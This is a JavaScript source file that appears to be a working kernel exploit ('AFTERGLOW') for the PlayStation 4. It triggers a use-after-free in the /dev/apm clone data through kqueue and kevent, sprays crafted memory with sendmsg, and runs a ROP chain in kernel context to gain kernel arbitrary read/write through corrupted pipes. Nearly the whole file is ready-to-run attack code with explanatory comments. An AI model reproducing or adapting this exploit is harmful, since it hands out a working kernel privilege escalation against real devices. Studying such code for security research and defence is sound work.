//#region Variables
const NUM_IOV = 7; // 0x70 bytes since sizeof(apm_clone_data) == 0x68
//#endregion
//#region Contants
const EVFILT_READ = -1;
const EV_ADD = 1;

let msg = undefined;
let msg_iov = undefined;

fn.sendmsg = new NativeFunction(0x1c, 'bint');
fn.kqueue = new NativeFunction(0x16a, 'number');
fn.kevent = new NativeFunction(0x16b, 'number');
//#endregion
//#region Functions
function init() {
  logger.info('Environment init started...');

  pin_to_core(MAIN_CORE);
  set_rtprio(RTP);

  msg = msghdr.new();
  msg_iov = iovec.new(mem.alloc(iovec.sizeof * NUM_IOV));

  msg.msg_iov = msg_iov.addr;
  msg.msg_iovlen = NUM_IOV;

  make_karw_pipe();

  // read gadgets to init pte so that kernel context can use it
  arw.view(impl.wk_LEAVE_RET).getBInt(0, true);
  arw.view(impl.lc_getcontext).getBInt(0, true);
  arw.view(impl.wk_POP_RAX_RET).getBInt(0, true);
  arw.view(impl.wk_POP_RBX_RET).getBInt(0, true);
  arw.view(impl.wk_POP_RSI_RET).getBInt(0, true);
  arw.view(impl.wk_POP_RDI_RET).getBInt(0, true);
  arw.view(impl.wk_ADD_RAX_RDI_RET).getBInt(0, true);
  arw.view(impl.wk_MOV_RSP_RDI_RET).getBInt(0, true);
  arw.view(impl.wk_MOV_RAX_QWORD_PTR_RDI_RET).getBInt(0, true);
  arw.view(impl.wk_MOV_QWORD_PTR_RDI_RAX_RET).getBInt(0, true);
  arw.view(impl.wk_MOV_QWORD_PTR_RDI_RSI_RET).getBInt(0, true);
  arw.view(impl.wk_PUSH_QWORD_PTR_RBX_JMP_QWORD_PTR_RAX).getBInt(0, true);

  logger.info('Environment init completed !!');
}

function cleanup() {
  logger.info('Environment cleanup started...');

  mem.free(msg_iov.addr);
  mem.free(msg.addr);

  logger.info('Environment cleanup completed !!');
}

// build rop to run in kernel context that makes master/victim pipe karw
function build_krop(stack, frame) {
  const targets = [
    {
      fd: master_pipe[0],
      name: 'master_pipe',
    },
    {
      fd: victim_pipe[0],
      name: 'victim_pipe',
    },
  ];

  const insts = [];

  insts.push(impl.wk_POP_RDI_RET);
  frame.valueof(insts, 'context');
  insts.push(impl.lc_getcontext);

  frame.load(insts, 'context');

  insts.push(impl.wk_POP_RDI_RET);
  insts.push(8);
  insts.push(impl.wk_ADD_RAX_RDI_RET);

  frame.store(insts, 'rbx_addr');

  frame.pop(insts, impl.wk_POP_RDI_RET, 'rbx_addr');
  insts.push(impl.wk_MOV_RAX_QWORD_PTR_RDI_RET);

  frame.store(insts, 'kq');

  insts.push(impl.wk_POP_RDI_RET);
  insts.push(0x98);
  insts.push(impl.wk_ADD_RAX_RDI_RET);

  frame.store(insts, 'kq_fdp_addr');

  frame.pop(insts, impl.wk_POP_RDI_RET, 'kq_fdp_addr');
  insts.push(impl.wk_MOV_RAX_QWORD_PTR_RDI_RET);

  frame.store(insts, 'kq_fdp');

  frame.pop(insts, impl.wk_POP_RDI_RET, 'kq_fdp');
  insts.push(impl.wk_MOV_RAX_QWORD_PTR_RDI_RET);

  frame.store(insts, 'fdt_ofiles');

  for (const { fd, name } of targets) {
    frame.load(insts, 'fdt_ofiles');
    insts.push(impl.wk_POP_RDI_RET);
    insts.push(fd * k_filedesc_sizeof);
    insts.push(impl.wk_ADD_RAX_RDI_RET);

    frame.store(insts, `${name}_file_addr`);

    frame.pop(insts, impl.wk_POP_RDI_RET, `${name}_file_addr`);
    insts.push(impl.wk_MOV_RAX_QWORD_PTR_RDI_RET);

    frame.store(insts, `${name}_file`);

    frame.pop(insts, impl.wk_POP_RDI_RET, `${name}_file`);
    insts.push(impl.wk_MOV_RAX_QWORD_PTR_RDI_RET);

    frame.store(insts, `${name}_f_data`);
  }

  frame.load(insts, 'master_pipe_f_data');
  insts.push(impl.wk_POP_RDI_RET);
  insts.push(0x10);
  insts.push(impl.wk_ADD_RAX_RDI_RET);

  frame.store(insts, 'master_pipe_buffer_addr');

  frame.pop(insts, impl.wk_POP_RSI_RET, 'victim_pipe_f_data');
  frame.pop(insts, impl.wk_POP_RDI_RET, 'master_pipe_buffer_addr');
  insts.push(impl.wk_MOV_QWORD_PTR_RDI_RSI_RET);

  frame.pop(insts, impl.wk_POP_RBX_RET, 'kq');
  insts.push(impl.wk_POP_RAX_RET);
  insts.push(0);

  insts.push(impl.wk_LEAVE_RET);

  stack.prepare(insts, frame);
}

/*
  opens /dev/apm root fd and clones /dev/apm0, where each clone updates dev->si_drv1 to newest 
  apm_clone_data then queue an EV_ADD kevent on kqueue which allocate knote and assigned 
  apm_clone_data to kn->kn_hook, then trigger UAF in apm_clone_data by closing aliased /dev/apm0
  which drops apm_clone_data while still being referenced in in knote->kn_hook, the subsequent 
  kevent will do KN_LIST_LOCK(kn) and calls kn->kn_knlist->kl_lock with kn->kn_knlist->kl_lockarg
  as rdi, and since (kn->kn_knlist == kn->kn_hook + 0x30) we can be control it by spraying UAF 
  apm_clone_data and run userland gadgets (since ps4 does not have SMAP/SMEP enabled) to
  make karw using rop
*/
function make_karw() {
  const stack = new Stack(0x1000);
  const frame = new Frame([
    'context',
    'rbx_addr',
    'kq',
    'kq_fdp_addr',
    'kq_fdp',
    'fdt_ofiles',
    'master_pipe_file_addr',
    'victim_pipe_file_addr',
    'master_pipe_file',
    'victim_pipe_file',
    'master_pipe_f_data',
    'victim_pipe_f_data',
    'master_pipe_buffer_addr',
  ]);

  const context = mem.alloc(0x2c0); // stores kernel context registers dump to be used later
  const dummy_acpi_sc = mem.alloc(0xd8); // sizeof(acpi_softc), used to avoid null deref when f_event (apmreadfilt) is called to check clone->acpi_sc->acpi_next_sstate

  frame.set_value('context', context);

  build_krop(stack, frame);

  const sp = stack.sp;

  // used to overwrite apm_clone_data
  arw.view(msg_iov.addr).setBInt(0x18, dummy_acpi_sc, true);
  arw.view(msg_iov.addr).setBInt(0x38, impl.wk_MOV_RSP_RDI_RET, true);
  arw.view(msg_iov.addr).setBInt(0x40, impl.wk_RET, true);
  arw.view(msg_iov.addr).setBInt(0x48, impl.wk_RET, true);
  arw.view(msg_iov.addr).setBInt(0x50, impl.wk_RET, true);
  arw.view(msg_iov.addr).setBInt(0x58, sp, true);

  const kq_fd = fn.kqueue.invoke();
  if (kq_fd === -1) {
    throw new SyscallError('Unable to get kqueue !!');
  }

  logger.debug(`kq_fd: ${kq_fd}`);

  const root_fd = fn.open.invoke('/dev/apm');
  if (root_fd === -1) {
    throw new Error('Unable to open fd !!');
  }

  logger.debug(`root_fd: ${root_fd}`);

  const clone_fd = fn.open.invoke(`/dev/apm0`);
  if (clone_fd === -1) {
    throw new Error('Unable to open fd !!');
  }

  logger.debug(`clone_fd: ${clone_fd}`);

  const clone_fd_alias = fn.open.invoke(`/dev/apm0`);
  if (clone_fd_alias === -1) {
    throw new Error('Unable to open fd !!');
  }

  logger.debug(`clone_fd_alias: ${clone_fd_alias}`);

  const evt = kevent.new();
  evt.ident = clone_fd;
  evt.filter = EVFILT_READ;
  evt.flags = EV_ADD;

  // queues /dev/apm0's clone in kqueue, which allocates knote and sets kn->kn_hook to apm_clone_data
  let n = fn.kevent.invoke(kq_fd, evt.addr, 1, 0, 0, 0);
  if (n === -1) {
    throw new SyscallError('Unable to kevent !!');
  }

  logger.debug(`triggered: ${n}`);

  // frees apm_clone_data which causes UAF since kn->kn_hook still references it
  fn.close.invoke(clone_fd_alias);

  // sprays crafted apm_clone_data to UAF
  for (let i = 0; i < 0x100; i++) {
    fn.sendmsg.invoke(0, msg.addr, 0);
  }

  // calls kqueue_register then KN_LIST_LOCK(kn) which trigger our krop
  // kevent returns -1 if krop has been executed successfully since leave; ret;
  // uses previous rbp which return outside kqueue_register and fails to kevent
  n = fn.kevent.invoke(kq_fd, evt.addr, 1, 0, 0, 0);
  if (n !== -1) {
    throw new Error('Unable to run krop !!');
  }

  logger.debug(`triggered: ${n}`);

  const kq = frame.get_value('kq');
  const kq_fdp = frame.get_value('kq_fdp');
  fdt_ofiles = frame.get_value('fdt_ofiles');
  const master_pipe_file = frame.get_value('master_pipe_file');
  const victim_pipe_file = frame.get_value('victim_pipe_file');
  const master_pipe_f_data = frame.get_value('master_pipe_f_data');
  const victim_pipe_f_data = frame.get_value('victim_pipe_f_data');

  logger.debug(`kq: ${kq}`);
  logger.debug(`kq_fdp: ${kq_fdp}`);
  logger.debug(`fdt_ofiles: ${fdt_ofiles}`);
  logger.debug(`master_pipe_file: ${master_pipe_file}`);
  logger.debug(`victim_pipe_file: ${victim_pipe_file}`);
  logger.debug(`master_pipe_f_data: ${master_pipe_f_data}`);
  logger.debug(`victim_pipe_f_data: ${victim_pipe_f_data}`);

  kv = new KernelView(master_pipe, victim_pipe);

  inc_karw_pipe_refcnt();

  logger.info('Achieved kernel ARW !!');

  kernel_base = kview(kq).getBInt(0x60, true).sub(impl.k_kl_lock);
  logger.debug(`kernel_base: ${kernel_base}`);

  // addr of UAF malloc
  const apm_clone_data = arw.view(context).getBInt(0, true).sub(0x30);
  logger.debug(`apm_clone_data: ${apm_clone_data}`);

  // cleanup knote with UAF and clears kqueue knlist size to avoid knote_drop
  const kn = arw.view(context).getBInt(0x70, true);
  logger.debug(`kn: ${kn}`);

  kview(kq).setUint32(0xa4, 0, true); // kq_knlistsize

  kview(kn).setBInt(0x10, 0, true); // kn_knlist
  kview(kn).setUint32(0x50, 8, true); // KN_DETACHED
  kview(kn).setBInt(0x70, 0, true); // kn_hook

  fn.close.invoke(kq_fd);
  fn.close.invoke(root_fd);
  fn.close.invoke(clone_fd);
}

async function exploit_main() {
  logger.info('===AFTERGLOW===');

  try {
    init();
    make_karw();
  } finally {
    try {
      cleanup();
    } catch (cleanup_err) {
      logger.error(`Unable to cleanup: ${cleanup_err}`);
    }
  }

  logger.info('===END===');
}
//#region Structs
const iovec = new Struct('iovec', [
  { type: 'Uint64', name: 'iov_base' },
  { type: 'Uint64', name: 'iov_len' },
]);

const msghdr = new Struct('msghdr', [
  { type: 'Uint64', name: 'msg_name' },
  { type: 'Uint32', name: 'msg_namelen' },
  { type: 'iovec*', name: 'msg_iov' },
  { type: 'Int32', name: 'msg_iovlen' },
  { type: 'Uint64', name: 'msg_control' },
  { type: 'Uint32', name: 'msg_controllen' },
  { type: 'Int32', name: 'msg_flags' },
]);

const kevent = new Struct('kevent', [
  { type: 'Uint64', name: 'ident' },
  { type: 'Int16', name: 'filter' },
  { type: 'Uint16', name: 'flags' },
  { type: 'Uint32', name: 'fflags' },
  { type: 'Int64', name: 'data' },
  { type: 'Uint64', name: 'udata' },
]);
//#endregion
